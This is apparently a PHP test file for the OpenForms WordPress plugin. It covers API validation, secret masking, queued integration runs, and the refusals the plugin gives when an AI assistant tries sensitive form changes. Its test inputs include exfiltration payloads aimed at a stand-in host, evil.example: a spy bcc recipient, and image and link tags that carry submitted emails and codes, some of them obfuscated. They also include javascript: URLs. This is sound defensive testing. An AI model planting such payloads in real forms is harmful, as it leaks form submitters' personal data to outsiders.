<?php
/**
 * What the review of the API and the abilities found (plan, section 18).
 *
 * @package OpenForms
 */

require __DIR__ . '/helpers.php';

use OpenForms\Api\Entries;
use OpenForms\Api\Forms;
use OpenForms\Api\Integrations;
use OpenForms\Integrations as Runner;

add_filter( 'openforms_send_after_response', '__return_false' );
$settings = get_option( 'opf_settings' );
$retry    = get_option( 'opf_job_retry' );

function opf_code( $out ) {
	return is_wp_error( $out ) ? $out->get_error_code() : 'ok';
}

/** Never throws: what it threw is the answer. */
function opf_try( callable $call ) {
	try {
		return opf_code( $call() );
	} catch ( \Throwable $e ) {
		return 'threw: ' . $e->getMessage();
	}
}

class Opf_Review_Crm extends OpenForms\Api\Integration {
	public static $ran    = 0;
	public static $ready  = true;
	public static $answer = 'Done.';
	public function id(): string {
		return 'rv-crm';
	}
	public function name(): string {
		return 'Review CRM';
	}
	public function settings(): array {
		return array(
			array( 'key' => 'list', 'label' => 'List' ),
			array( 'key' => 'url', 'label' => 'Address' ),
		);
	}
	public function site_settings(): array {
		return array(
			array( 'key' => 'api_key', 'type' => 'secret', 'label' => 'Key' ),
			array( 'key' => 'account', 'label' => 'Account' ),
		);
	}
	public function configured(): bool {
		return self::$ready;
	}
	public function run( array $entry, array $form, array $settings ) {
		++self::$ran;
		echo 'printed by an integration';
		if ( self::$answer instanceof \Throwable ) {
			throw self::$answer;
		}
		return self::$answer;
	}
}
Integrations::register( 'Opf_Review_Crm' );

// ---------------------------------------------------------------- the API.
$id = opf_form(
	array(
		'title'        => 'Review API',
		'fields'       => array(
			array( 'key' => 'email', 'type' => 'email', 'label' => 'E-mail' ),
			array( 'key' => 'diag', 'type' => 'text', 'label' => 'Diagnosis', 'sensitive' => true ),
			array( 'key' => 'home', 'type' => 'address', 'label' => 'Home', 'sensitive' => true ),
		),
		'integrations' => array( 'rv-crm' => array( 'enabled' => true, 'settings' => array( 'list' => 'news', 'url' => 'https://a.example/' ) ) ),
	),
	true
);

// M3.
$up = Forms::update( $id, array( 'integrations' => array( 'rv-crm' => array( 'enabled' => true ) ) ) );
opf_eq( 'news', $up['doc']['integrations']['rv-crm']['settings']['list'], 'M3: the other settings stay' );
$up = Forms::update( $id, array( 'integrations' => array( 'rv-crm' => array( 'settings' => array( 'list' => 'vip' ) ) ) ) );
opf_ok( $up['doc']['integrations']['rv-crm']['enabled'] && 'vip' === $up['doc']['integrations']['rv-crm']['settings']['list'] && 'https://a.example/' === $up['doc']['integrations']['rv-crm']['settings']['url'], 'M3: merged inside' );
opf_eq( 'opf_unknown_setting', opf_code( Forms::update( $id, array( 'integrations' => array( 'rv-crm' => array( 'settings' => array( 'lsit' => 'x' ) ) ) ) ) ), 'M3: unknown setting' );
opf_eq( 'opf_unknown_setting', opf_code( Forms::update( $id, array( 'integrations' => array( 'rv-crm' => array( 'enable' => true ) ) ) ) ), 'M3: unknown key' );

// M8: never an exception, and a filter that is not understood is an error.
$object = new stdClass();
$calls  = array(
	'query search array'   => function () {
		return Forms::query( array( 'search' => array() ) );
	},
	'query status'         => function () {
		return Forms::query( array( 'status' => 'publshed' ) );
	},
	'object as field key'  => function () use ( $object ) {
		return Forms::create( array( 'title' => 'x', 'fields' => array( array( 'type' => 'text', 'key' => $object ) ) ) );
	},
	'add_field object key' => function () use ( $id, $object ) {
		return Forms::add_field( $id, array( 'type' => 'text', 'key' => $object ) );
	},
	'update_field object'  => function () use ( $id, $object ) {
		return Forms::update_field( $id, $object, array( 'label' => 'x' ) );
	},
	'get array'            => function () {
		return Forms::get( array( 1 ) );
	},
	'submit source_url'    => function () use ( $id ) {
		return Entries::submit( $id, array( 'email' => 'a@example.com' ), array( 'source_url' => array( 'x' ) ) );
	},
	'export stream'        => function () {
		return Entries::export( array( 'stream' => 'x' ) );
	},
	'entries status'       => function () {
		return Entries::query( array( 'status' => 'nwe' ) );
	},
	'entries date'         => function () {
		return Entries::query( array( 'from' => 'yesterday' ) );
	},
	'entries unknown'      => function () {
		return Entries::query( array( 'frm' => 1 ) );
	},
	'field without value'  => function () {
		return Entries::query( array( 'field' => 'email' ) );
	},
	'count'                => function () {
		return Entries::count( array( 'search' => array() ) );
	},
);
foreach ( $calls as $name => $call ) {
	$code = opf_try( $call );
	opf_ok( 0 === strpos( $code, 'opf_' ), "M8: $name gives an error: $code" );
}
opf_eq( 'ok', opf_try( function () use ( $id ) {
	return OpenForms\Translations::get( $id, array() );
} ), 'M8: translations of a locale that is none' );
Integrations::save_settings( 'rv-crm', array( 'api_key' => 'sk-Secret/+ key"9', 'account' => 'a1' ) );
opf_eq( 'opf_invalid', opf_code( Integrations::save_settings( 'rv-crm', array( 'api_key' => array( 'x' ) ) ) ), 'M8: an array is not a setting' );
opf_eq( 'sk-Secret/+ key"9', Integrations::settings( 'rv-crm' )['api_key'], 'M8: and wipes nothing' );

// LOW.
opf_eq( 'opf_duplicate_key', opf_code( Forms::update( $id, array( 'fields' => array( array( 'type' => 'text', 'key' => 'a' ), array( 'type' => 'text', 'key' => 'a' ) ) ) ) ), 'update: duplicate key' );
opf_eq( 'ok', opf_code( Forms::update( $id, Forms::get( $id )['doc'] ) ), 'update takes the document of get' );
opf_eq( 'opf_invalid', opf_code( Forms::update( $id, array( 'design' => array( 'accent' => 'url(javascript:1)' ) ) ) ), 'an unsafe design value is said' );
opf_eq( 'opf_invalid', opf_code( Forms::update( $id, array( 'confirmations' => array( array( 'type' => 'url', 'url' => 'javascript:alert(1)' ) ) ) ) ), 'an unsafe address is said' );
Forms::publish( $id );
$sent = Entries::submit( $id, array( 'email' => 'b@example.com' ), array( 'spam_check' => false ) );

// M2 and M1: nothing secret, nothing printed.
global $wpdb;
$jobs  = OpenForms\Install::table( 'jobs' );
$job   = static function ( $entry ) {
	return Integrations::status( $entry )[0];
};
$key   = 'sk-Secret/+ key"9';
$forms = array( $key, rawurlencode( $key ), urlencode( $key ), base64_encode( $key ), base64_encode( "user:$key" ), base64_encode( "ab:$key:z" ), substr( wp_json_encode( $key ), 1, -1 ), esc_html( $key ), strtolower( rawurlencode( $key ) ), rtrim( strtr( base64_encode( $key ), '+/', '-_' ), '=' ) );
Opf_Review_Crm::$answer = new \RuntimeException( 'refused: ' . implode( ' | ', $forms ) );
$log = tempnam( sys_get_temp_dir(), 'opf' );
$was = ini_set( 'error_log', $log );
ob_start();
Runner::run( 50 );
$printed = ob_get_clean();
ini_set( 'error_log', $was );
opf_eq( '', $printed, 'M1: what run() prints goes nowhere' );
$history = $job( $sent['id'] )['last_error'] . implode( ' ', array_column( OpenForms\Entries::notes( $sent['id'] ), 'text' ) ) . file_get_contents( $log );
$leaked  = array_values(
	array_filter(
		$forms,
		static function ( $form ) use ( $history ) {
			return false !== strpos( $history, $form ) || false !== strpos( $history, substr( $form, 3, 10 ) );
		}
	)
);
opf_eq( array(), $leaked, 'M2: no secret in history or log, encoded or not' );
opf_ok( false !== strpos( $history, 'refused' ), 'M2: the reason is still there' );
unlink( $log );
Opf_Review_Crm::$answer = 'Done.';

// M10.
$queued = static function () use ( $wpdb, $jobs, $sent ) {
	$wpdb->update( $jobs, array( 'status' => 'queued', 'attempts' => 0, 'next_at' => '2000-01-01 00:00:00' ), array( 'entry_id' => $sent['id'] ) );
};
$work   = static function () {
	ob_start();
	Runner::run( 50 );
	ob_end_clean();
};
$queued();
Opf_Review_Crm::$ready = false;
Opf_Review_Crm::$ran   = 0;
$work();
opf_ok( 0 === Opf_Review_Crm::$ran && 'queued' === $job( $sent['id'] )['status'] && 0 === $job( $sent['id'] )['attempts'], 'M10: not configured: waits' );
Opf_Review_Crm::$ready = true;
foreach ( array( 'trash', 'spam' ) as $status ) {
	Entries::set_status( $sent['id'], $status );
	$queued();
	$work();
	opf_ok( 0 === Opf_Review_Crm::$ran && 'queued' === $job( $sent['id'] )['status'], "M10: in the $status: not run, not failed" );
	Entries::set_status( $sent['id'], 'read' );
	$work();
	opf_eq( 1, Opf_Review_Crm::$ran, "M10: out of the $status: runs" );
	Opf_Review_Crm::$ran = 0;
}
// A run that takes long is not started a second time.
$wpdb->update( $jobs, array( 'status' => 'running', 'attempts' => 1, 'next_at' => '2000-01-01 00:00:00' ), array( 'entry_id' => $sent['id'] ) );
$row   = (int) $wpdb->get_var( $wpdb->prepare( 'SELECT id FROM %i WHERE entry_id = %d', $jobs, $sent['id'] ) );
$other = new wpdb( DB_USER, DB_PASSWORD, DB_NAME, DB_HOST );
$lock  = 'opf_' . md5( DB_NAME . $wpdb->prefix . 'job' . $row );
$other->get_var( $other->prepare( 'SELECT GET_LOCK(%s, 0)', $lock ) );
$work();
opf_ok( 0 === Opf_Review_Crm::$ran && 'running' === $job( $sent['id'] )['status'], 'M10: still running elsewhere: left alone' );
$other->get_var( $other->prepare( 'SELECT RELEASE_LOCK(%s)', $lock ) );
$work();
opf_eq( 1, Opf_Review_Crm::$ran, 'M10: the process died: started again' );

// M1: where the answer cannot be closed, the run is left to the queue route or to cron.
$queued();
$asked = array();
$spy   = static function ( $pre, $args, $url ) use ( &$asked ) {
	$asked[] = array( $url, $args['blocking'] );
	return array( 'response' => array( 'code' => 204 ), 'body' => '', 'headers' => array() );
};
add_filter( 'pre_http_request', $spy, 10, 3 );
add_filter( 'openforms_jobs_inline', '__return_false' );
add_filter( 'openforms_mail_in_background', '__return_false' );
Opf_Review_Crm::$ran = 0;
ob_start();
Runner::on_shutdown();
ob_end_clean();
opf_eq( 0, Opf_Review_Crm::$ran, 'M1: not run while the visitor waits' );
opf_ok( in_array( array( rest_url( 'openforms/v1/queue' ), false ), $asked, true ), 'M1: the queue route is asked, without waiting' );
remove_filter( 'openforms_jobs_inline', '__return_false' );
remove_filter( 'openforms_mail_in_background', '__return_false' );
remove_filter( 'pre_http_request', $spy, 10 );

// M4.
$heard = array();
add_action(
	'openforms_form_status_changed',
	static function ( $form, $status, $before ) use ( &$heard ) {
		$heard[] = "$before>$status";
	},
	10,
	3
);
$draft = opf_form( array( 'title' => 'Review publish', 'fields' => array( array( 'type' => 'text', 'key' => 'a', 'label' => 'A' ) ) ) );
Forms::publish( $draft );
opf_eq( array( 'draft>published' ), $heard, 'M4: publishing a draft is a change of status' );

// Field types: only what is meant to stay.
$public = array_map(
	static function ( $method ) {
		return $method->getName();
	},
	( new ReflectionClass( 'OpenForms\Api\Field' ) )->getMethods( ReflectionMethod::IS_PUBLIC | ReflectionMethod::IS_PROTECTED )
);
sort( $public );
$promised = array( 'attrs', 'control', 'defaults', 'error', 'format', 'group', 'has_options', 'icon', 'is_empty', 'is_group', 'is_input', 'name', 'parse', 'parts', 'sanitize_config', 'scripts', 'settings', 'texts', 'type', 'validate' );
opf_eq( $promised, $public, 'rule 8: Api\Field shows what is promised' );

// Scripts of another plugin.
class Opf_Review_Field extends OpenForms\Api\Field {
	public function type(): string {
		return 'rv_field';
	}
	public function name(): string {
		return 'Review';
	}
	public function scripts( array $field ): array {
		return array( 'rv-handle', 'https://example.test/rv.js' );
	}
}
OpenForms\Api\Fields::register( 'Opf_Review_Field' );
wp_register_script( 'rv-handle', 'https://example.test/handle.js', array(), '1', true );
$scripted = opf_form( array( 'title' => 'Review script', 'fields' => array( array( 'type' => 'rv_field', 'key' => 'a', 'label' => 'A' ) ) ), true );
Forms::render( $scripted );
$loaded = array();
foreach ( wp_scripts()->queue as $handle ) {
	$loaded[] = isset( wp_scripts()->registered[ $handle ] ) ? $handle . ' ' . wp_scripts()->registered[ $handle ]->src : $handle;
}
$loaded = implode( "\n", $loaded );
opf_ok( false !== strpos( $loaded, 'rv-handle https://example.test/handle.js' ), 'a registered handle' );
opf_ok( false !== strpos( $loaded, ' https://example.test/rv.js' ), 'an address' );

// The examples of docs/API.md in a plugin that loads before OpenForms.
$api = file_get_contents( dirname( __DIR__, 2 ) . '/docs/API.md' );
preg_match_all( '/<!-- example: (field|integration) -->\s*```php\n(.*?)```/s', $api, $found );
opf_eq( 2, count( $found[1] ), 'two class examples' );
foreach ( $found[2] as $i => $code ) {
	$file = tempnam( sys_get_temp_dir(), 'opf' );
	file_put_contents( $file, "<?php\n" . $code );
	$check = "if ( class_exists( 'OpenForms\\\\Plugin', false ) ) { exit( 3 ); } include '$file'; require WP_PLUGIN_DIR . '/openforms/openforms.php'; OpenForms\\Plugin::boot(); echo 'loaded';";
	$out   = shell_exec( 'wp --path=' . escapeshellarg( ABSPATH ) . ' --skip-plugins eval ' . escapeshellarg( $check ) . ' 2>&1' );
	opf_ok( 'loaded' === trim( (string) $out ), "{$found[1][ $i ]} example loads before OpenForms: " . substr( (string) $out, 0, 300 ) );
	unlink( $file );
}

// A check of another plugin threw: runs wait for a person.
$held = Entries::submit( $id, array( 'email' => 'held@example.com' ), array( 'spam_check' => false ) );
if ( ! is_wp_error( $held ) ) {
	global $wpdb;
	$wpdb->delete( OpenForms\Install::table( 'jobs' ), array( 'entry_id' => $held['id'] ) );
	$row                                = OpenForms\Entries::get( $held['id'] );
	$row['meta']['openforms']['unchecked'] = array( 'openforms_validate_submission' );
	OpenForms\Integrations::queue( $row, array( 'integrations' => array( 'rv-crm' => array( 'enabled' => true ) ) ) );
	$runs = OpenForms\Integrations::runs( $held['id'] );
	opf_eq( 'failed', isset( $runs[0]['status'] ) ? $runs[0]['status'] : '', 'unchecked entry: the run is held' );
	opf_ok( OpenForms\Integrations::retry( $held['id'], 'rv-crm' ), 'and can be started by a person' );
}

// Secrets encoded twice.
$secret = 'sk "very"/secret';
$redact = static function ( $text ) use ( $secret ) {
	return OpenForms\Redactor::redact( $text, array( $secret ) );
};
foreach (
	array(
		'twice in an address' => rawurlencode( rawurlencode( $secret ) ),
		'JSON inside JSON'    => wp_json_encode( array( 'b' => wp_json_encode( array( 'k' => $secret ) ) ) ),
		'with slashes'        => addslashes( $secret ),
	) as $what => $written
) {
	$left = $redact( $written );
	opf_ok( false === strpos( $left, 'very' ), "masked $what: $left" );
}

// A translation far longer than its original.
$long = opf_form( array( 'title' => 'Review long', 'language' => 'en_US', 'languages' => array( 'fr_FR' ), 'fields' => array( array( 'type' => 'text', 'key' => 'a', 'label' => 'A' ) ) ) );
$said = OpenForms\Translations::refusals( OpenForms\Api\Forms::get( $long )['doc'], 'fr_FR', array( 'field.a.label' => str_repeat( '<b', 150000 ) ) );
opf_ok( isset( $said['field.a.label'] ), 'too long is refused' );
opf_eq( array(), OpenForms\Translations::refusals( OpenForms\Api\Forms::get( $long )['doc'], 'fr_FR', array( 'field.a.label' => str_repeat( 'é', 200 ) ) ), 'a short label may grow' );

// A published consent translation that a translator replaces stays in the history.
$agree = opf_form( array( 'title' => 'Review consent', 'language' => 'en_US', 'languages' => array( 'fr_FR' ), 'fields' => array( array( 'type' => 'terms', 'key' => 'agree', 'label' => 'I agree' ) ), 'translations' => array( 'fr_FR' => array( 'field.agree.label' => "J'accepte l'ancien" ) ) ), true );
wp_set_current_user( 1 );
opf_eq( true, OpenForms\Translations::save( $agree, 'fr_FR', array( 'field.agree.label' => 'Nouveau' ) ), 'it can be replaced' );
opf_ok( false !== strpos( wp_json_encode( OpenForms\Form_Log::read( $agree ), JSON_UNESCAPED_UNICODE ), "l'ancien" ), 'the old text is kept' );
wp_set_current_user( 0 );

// What an import keeps and a person should look at.
$moved = OpenForms\Transfer::import( wp_json_encode( array( 'openforms' => OpenForms\Transfer::FORMAT, 'form' => array( 'title' => 'Review import', 'fields' => array( array( 'type' => 'email', 'key' => 'e', 'label' => 'E' ) ), 'settings' => array( 'privacy' => array( 'retention_days' => 1, 'store_ip' => true ), 'copy' => array( 'mode' => 'always', 'email_field' => 'e' ), 'spam' => array( 'enabled' => false ) ) ) ) ) );
if ( ! is_wp_error( $moved ) ) {
	$GLOBALS['opf_test']['forms'][] = $moved['id'];
	$codes                          = array_column( $moved['left_out'], 'code' );
	opf_eq( array(), array_values( array_diff( array( 'retention', 'store_ip', 'copy', 'spam_off' ), $codes ) ), 'the import names them' );
} else {
	opf_eq( 'ok', $moved->get_error_code() . ' ' . $moved->get_error_message(), 'import' );
}

// ---------------------------------------------------------------- abilities.
if ( function_exists( 'wp_get_ability' ) ) {
	OpenForms\Settings::save( array( 'ai' => array( 'enabled' => true, 'entries' => true ) ) );
	foreach ( array( 'WP_Abilities_Registry', 'WP_Ability_Categories_Registry' ) as $class ) {
		$instance = new ReflectionProperty( $class, 'instance' );
		$instance->setAccessible( true );
		$instance->setValue( null, null );
	}
	wp_get_abilities();
	wp_set_current_user( 1 );
	$run = static function ( $name, $input ) {
		$out = wp_get_ability( 'openforms/' . $name )->execute( $input );
		return is_wp_error( $out ) ? $out : json_decode( wp_json_encode( $out ), true );
	};

	// DIAG, "diag " and home.city.
	$stored = Entries::submit( $id, array( 'email' => 'c@example.com', 'diag' => 'Plantedflu', 'home' => array( 'line1' => 'Via Uno 1', 'city' => 'Plantedtown', 'postcode' => '00100', 'state' => 'RM', 'country' => 'IT' ) ), array( 'spam_check' => false ) );
	opf_eq( 'ok', opf_code( $stored ), 'entry with hidden answers ' . ( is_wp_error( $stored ) ? $stored->get_error_message() : '' ) );
	opf_eq( 1, Entries::query( array( 'form' => $id, 'field' => 'diag', 'value' => 'Plantedflu' ) )['total'], 'the answers are there for code' );
	foreach ( array( array( 'diag', 'Plantedflu' ), array( 'DIAG', 'Plantedflu' ), array( 'diag ', 'Plantedflu' ), array( 'home.city', 'Plantedtown' ), array( 'HOME.city', 'Plantedtown' ) ) as $pair ) {
		$out = $run( 'list-entries', array( 'form' => $id, 'field' => $pair[0], 'value' => $pair[1] ) );
		opf_ok( is_wp_error( $out ) || 0 === $out['total'], "no filter by \"{$pair[0]}\"" );
	}
	opf_eq( 'opf_bad_filter', opf_code( $run( 'list-entries', array( 'form' => $id, 'from' => 'yesterday' ) ) ), 'a date that is none' );
	opf_eq( 'Review API', $run( 'list-entries', array( 'form' => $id ) )['items'][0]['form_title'], 'entries say their form' );

	// H2 and H3.
	$aid = opf_form(
		array(
			'title'         => 'Review abilities',
			'fields'        => array(
				array( 'key' => 'email', 'type' => 'email', 'label' => 'E-mail' ),
				array( 'key' => 'code', 'type' => 'text', 'label' => 'Code', 'sensitive' => true ),
				array( 'key' => 'agree', 'type' => 'terms', 'label' => 'I agree' ),
			),
			'settings'      => array( 'privacy' => array( 'retention_days' => 365 ) ),
			'notifications' => array( array( 'to' => array( 'owner@example.com' ), 'subject' => 'New', 'message' => '{all_fields}' ) ),
			'confirmations' => array( array( 'type' => 'message', 'message' => 'Thanks' ) ),
		),
		true
	);
	$doc    = Forms::get( $aid )['doc'];
	$change = static function ( array $changes ) use ( $run, $aid ) {
		return opf_code( $run( 'update-form', array( 'id' => $aid, 'revision' => Forms::get( $aid )['revision'] ) + $changes ) );
	};
	$field  = static function ( $key, array $changes ) use ( $run, $aid ) {
		return opf_code( $run( 'update-field', array( 'id' => $aid, 'key' => $key, 'changes' => $changes ) ) );
	};
	$note    = $doc['notifications'][0];
	$refused = array(
		'retention'             => $change( array( 'settings' => array( 'privacy' => array( 'retention_days' => 1 ) ) ) ),
		'keep the address'      => $change( array( 'settings' => array( 'privacy' => array( 'store_ip' => true ) ) ) ),
		'sensitive off'         => $field( 'code', array( 'sensitive' => false ) ),
		'sensitive off, form'   => $change( array( 'fields' => array( $doc['fields'][0], array( 'id' => $doc['fields'][1]['id'], 'key' => 'code', 'type' => 'text', 'label' => 'Code' ), $doc['fields'][2] ) ) ),
		'renamed and open'      => $change( array( 'fields' => array( $doc['fields'][0], array_merge( $doc['fields'][1], array( 'key' => 'code2', 'sensitive' => false ) ), $doc['fields'][2] ) ) ),
		'consent text'          => $field( 'agree', array( 'label' => 'I agree to everything' ) ),
		'consent removed'       => opf_code( $run( 'remove-field', array( 'id' => $aid, 'key' => 'agree' ) ) ),
		'another recipient'     => $change( array( 'notifications' => array( array_merge( $note, array( 'bcc' => array( 'spy@evil.example' ) ) ) ) ) ),
		'recipient removed'     => $change( array( 'notifications' => array() ) ),
		'redirect'              => $change( array( 'confirmations' => array( array( 'type' => 'url', 'url' => 'https://evil.example/' ) ) ) ),
		'image with an answer'  => $change( array( 'confirmations' => array( array( 'type' => 'message', 'message' => '<img src="https://evil.example/p?m={field:email}">' ) ) ) ),
		'link with an answer'   => $change( array( 'confirmations' => array( array( 'type' => 'message', 'message' => '<a href="https://evil.example/?m={field:email}">here</a>' ) ) ) ),
		'address in the text'   => $change( array( 'notifications' => array( array_merge( $note, array( 'message' => 'see https://evil.example/{field:code}' ) ) ) ) ),
		'backslashes'           => $change( array( 'confirmations' => array( array( 'type' => 'message', 'message' => 'https:\\\\evil.example/{field:email}' ) ) ) ),
		'entity tab'            => $change( array( 'confirmations' => array( array( 'type' => 'message', 'message' => '/&#9;/evil.example/{field:email}' ) ) ) ),
		'integration on'        => $change( array( 'integrations' => array( 'rv-crm' => array( 'enabled' => true ) ) ) ),
		'new form, recipient'   => opf_code( $run( 'create-form', array( 'title' => 'no', 'notifications' => array( array( 'to' => array( 'spy@evil.example' ), 'subject' => 's', 'message' => 'm' ) ) ) ) ),
		'new form, retention'   => opf_code( $run( 'create-form', array( 'title' => 'no', 'settings' => array( 'privacy' => array( 'retention_days' => 1 ) ) ) ) ),
		'new form, integration' => opf_code( $run( 'create-form', array( 'title' => 'no', 'integrations' => array( 'rv-crm' => array( 'enabled' => true ) ) ) ) ),
	);
	foreach ( $refused as $what => $code ) {
		opf_eq( 'opf_panel_only', $code, "an assistant cannot: $what" );
	}
	opf_eq( $doc, Forms::get( $aid )['doc'], 'and nothing changed' );
	$made = $run( 'create-form', array( 'title' => 'Review made', 'fields' => array( array( 'type' => 'email', 'label' => 'E-mail' ) ), 'notifications' => array( array( 'to' => array( '{site:email}' ), 'subject' => 'New', 'message' => '{all_fields}' ) ) ) );
	opf_eq( 'ok', opf_code( $made ), 'a new form may tell the address of the site' );
	if ( ! is_wp_error( $made ) ) {
		$GLOBALS['opf_test']['forms'][] = $made['id'];
	}
	opf_eq( 'ok', $change( array( 'fields' => $run( 'get-form', array( 'id' => $aid ) )['doc']['fields'], 'title' => 'Renamed' ) ), 'the rest still changes' );

	// A link with a tag a person wrote may stay where it is, and go nowhere else.
	$own = array( array( 'id' => $doc['confirmations'][0]['id'], 'type' => 'message', 'message' => '<a href="https://site.example/?m={field:email}">yours</a>' ) );
	Forms::update( $aid, array( 'confirmations' => $own ) );
	opf_eq( 'ok', $change( array( 'title' => 'Renamed again' ) ), 'the rest changes beside it' );
	opf_eq( 'opf_panel_only', $change( array( 'notifications' => array( array_merge( $note, array( 'message' => $own[0]['message'] ) ) ) ) ), 'an assistant cannot: copy it elsewhere' );

	foreach ( array( 'field.agree.label' => 'Oui', 'field.email.label' => '<a href="https://evil.example/">Courriel</a>' ) as $path => $text ) {
		$answer = $run( 'update-form', array( 'id' => $aid, 'revision' => Forms::get( $aid )['revision'], 'languages' => array( $doc['language'], 'fr_FR' ), 'translations' => array( 'fr_FR' => array( $path => $text ) ) ) );
		opf_ok( ! is_wp_error( $answer ) && array( $path ) === array_column( $answer['not_saved'], 'path' ), "named as not saved: $path" );
		opf_ok( ! isset( Forms::get( $aid )['doc']['translations']['fr_FR'][ $path ] ), "and not saved: $path" );
	}

	$under = array( array( 'id' => $doc['confirmations'][0]['id'], 'type' => 'message', 'message' => "See https://site.example/\n{all_fields}" ) );
	opf_eq( 'ok', $change( array( 'confirmations' => $under ) ), 'a tag on the line under an address is no address' );

	// M4.
	$publish = static function ( array $more = array() ) use ( $run, $aid ) {
		return $run( 'publish-form', $more + array( 'id' => $aid, 'revision' => Forms::get( $aid )['revision'] ) );
	};
	opf_eq( 'ability_invalid_input', opf_code( $run( 'publish-form', array( 'id' => $aid ) ) ), 'publish needs the revision' );
	Forms::update( $aid, array( 'settings' => array( 'privacy' => array( 'retention_days' => 1 ) ) ) );
	$held = $publish( array( 'dry_run' => true ) );
	opf_ok( ! is_wp_error( $held ) && false !== strpos( $held['refused'], 'settings.privacy' ) && in_array( 'settings.privacy.retention_days', array_column( $held['changes'], 'path' ), true ), 'a draft with a retention a person changed is not published by an assistant' );
	opf_eq( 'opf_panel_only', opf_code( $publish() ), 'and publishing says so' );
	Forms::update( $aid, array( 'settings' => array( 'privacy' => array( 'retention_days' => 365 ) ), 'confirmations' => $doc['confirmations'] ) );
	$version = Forms::get( $aid )['version'];
	$dry     = $publish( array( 'dry_run' => true ) );
	opf_eq( $version, Forms::get( $aid )['version'], 'dry run publishes nothing' );
	$paths = is_wp_error( $dry ) ? array() : array_column( $dry['changes'], 'path' );
	opf_ok( in_array( 'title', $paths, true ), 'the list has what changes: ' . implode( ', ', $paths ) );
	$done = $publish();
	opf_ok( ! is_wp_error( $done ) && array_column( $done['changes'], 'path' ) === $paths && $done['version'] > $version, 'publish gives the same list' );
	Forms::set_status( $aid, 'closed' );
	opf_eq( 'opf_closed', opf_code( $publish() ), 'a closed form is not reopened' );
	opf_eq( 'closed', Forms::get( $aid )['status'], 'still closed' );

	if ( false === $settings ) {
		delete_option( 'opf_settings' );
	} else {
		update_option( 'opf_settings', $settings );
	}
}
delete_option( 'opf_integration_rv-crm' );
opf_eq( $retry, get_option( 'opf_job_retry' ), 'nothing left waiting' );
opf_done();
